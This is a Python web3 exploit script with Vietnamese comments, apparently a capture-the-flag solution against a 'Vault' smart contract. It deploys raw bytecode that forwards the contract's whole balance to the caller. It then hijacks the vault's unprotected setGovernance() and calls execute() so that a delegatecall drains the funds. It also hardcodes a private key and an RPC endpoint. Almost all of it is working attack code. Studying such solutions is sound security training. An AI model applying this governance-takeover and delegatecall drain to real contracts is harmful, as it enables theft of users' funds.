from web3 import Web3

RPC_URL = "http://135.235.193.111:35474"
PRIVATE_KEY = "0x59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d"
VAULT_ADDRESS = "0xe7f1725E7734CE288F8367e1Bb143E90bb3F0512"

# Kết nối tới mạng
w3 = Web3(Web3.HTTPProvider(RPC_URL))
account = w3.eth.account.from_key(PRIVATE_KEY)
player = account.address
print(f"[*] Ví người chơi: {player}")

def send_tx(tx_dict):
    tx_dict['nonce'] = w3.eth.get_transaction_count(player)
    
    #[FIX cho Web3.py v7]: Tránh xung đột chuẩn EIP-1559 và Legacy Gas
    if 'maxFeePerGas' not in tx_dict and 'gasPrice' not in tx_dict:
        tx_dict['gasPrice'] = w3.eth.gas_price
        
    if 'gas' not in tx_dict:
        tx_dict['gas'] = 3000000
    
    signed_tx = w3.eth.account.sign_transaction(tx_dict, PRIVATE_KEY)
    # [FIX cho Web3.py v7]: Đổi từ rawTransaction sang raw_transaction
    tx_hash = w3.eth.send_raw_transaction(signed_tx.raw_transaction)
    print(f"[*] Đang xử lý giao dịch: {tx_hash.hex()} ...")
    receipt = w3.eth.wait_for_transaction_receipt(tx_hash)
    return receipt

# 2. Deploy Contract Tấn công
print("\n[*] Bước 1: Deploying Malicious Contract...")
# Bytecode này thực thi: payable(msg.sender).call{value: address(this).balance}("");
malicious_bytecode = "0x600e80600b6000396000f360006000600060003031335af100"

tx_deploy = {
    'to': None, # Deploy contract thì trường 'to' để trống
    'data': malicious_bytecode,
    'chainId': w3.eth.chain_id
}
receipt = send_tx(tx_deploy)
attack_address = receipt.contractAddress
print(f"[+] Malicious contract đã được deploy tại: {attack_address}")

# 3. Khởi tạo đối tượng tương tác với Vault
vault_abi = [
    {"inputs":[{"internalType":"address","name":"_g","type":"address"}],"name":"setGovernance","outputs":[],"stateMutability":"nonpayable","type":"function"},
    {"inputs":[{"internalType":"bytes","name":"data","type":"bytes"}],"name":"execute","outputs":[],"stateMutability":"nonpayable","type":"function"},
    {"inputs":[],"name":"isSolved","outputs":[{"internalType":"bool","name":"","type":"bool"}],"stateMutability":"view","type":"function"}
]
vault = w3.eth.contract(address=VAULT_ADDRESS, abi=vault_abi)

# 4. Chiếm quyền Governance
print("\n[*] Bước 2: Gọi setGovernance() đổi mục tiêu...")
tx_set_gov = vault.functions.setGovernance(attack_address).build_transaction({
    'chainId': w3.eth.chain_id
})
send_tx(tx_set_gov)

# 5. Rút tiền
print("\n[*] Bước 3: Gọi execute() kích hoạt delegatecall để drain Vault...")
tx_execute = vault.functions.execute(b"").build_transaction({
    'chainId': w3.eth.chain_id
})
send_tx(tx_execute)

# 6. Kiểm tra lại kết quả
is_solved = vault.functions.isSolved().call()
if is_solved:
    print("\n[+] Xong! Vault đã bị vét sạch (isSolved = True). Hãy quay lại terminal nc để lấy FLAG!")
else:
    print("\n[-] Có lỗi xảy ra, kiểm tra lại.")